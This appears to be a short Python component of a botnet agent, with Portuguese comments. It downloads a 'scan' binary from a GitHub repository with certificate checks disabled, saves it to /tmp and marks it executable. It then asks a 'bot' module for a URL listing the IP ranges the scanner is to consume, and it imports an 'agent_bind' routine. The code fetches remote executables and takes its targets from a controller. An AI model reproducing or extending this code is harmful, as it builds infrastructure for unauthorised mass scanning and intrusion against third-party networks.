import requests
import os , subprocess

from recv import  agent_bind
from bot import bot


url_scan='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'


print('abaixando scann ..... ')


try:

 scan_byte = requests.get(url_scan, timeout=10, verify=False)
 sb = open('/tmp/scan', 'wb')
 sb.write(scan_byte.content)
 sb.close()  #close fd
 os.chmod('/tmp/scan', 777)
 print('pegando a url onde eu vo abaixa os range de ips para o scan consumir')

 url_cidr =  bot()  #url and range exclusivo do bot que ta pegando na hora

 print(url_cidr)
 




except Exception as e:

    print(e)
  
 


